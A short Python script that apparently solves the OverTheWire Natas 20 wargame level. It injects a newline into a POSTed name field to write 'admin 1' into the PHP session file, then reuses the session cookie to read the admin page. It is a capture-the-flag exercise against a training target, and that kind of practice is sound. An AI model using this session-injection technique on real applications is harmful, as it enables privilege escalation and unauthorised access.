import requests
from concurrent.futures import ThreadPoolExecutor, as_completed
import re

URL = "http://natas20.natas.labs.overthewire.org?debug"
AUTH = ("natas20", "<password>")
USERNAME = 'admin'

def render(id):
    print(f"Attempted login with session id: '{id}'\033[K", end='\r', flush=True)

def upload_and_read_admin_line():  
    data={"name": "test\nadmin 1"}
    response = requests.post(url=URL, auth=AUTH, data=data)
    match = re.search(r'mysess_(\w+)', response.text)
    session_id = match.group(1)
    cookies={"PHPSESSID": session_id}
    response = requests.get(url=URL, auth=AUTH, cookies=cookies)
    print(response.text)


upload_and_read_admin_line()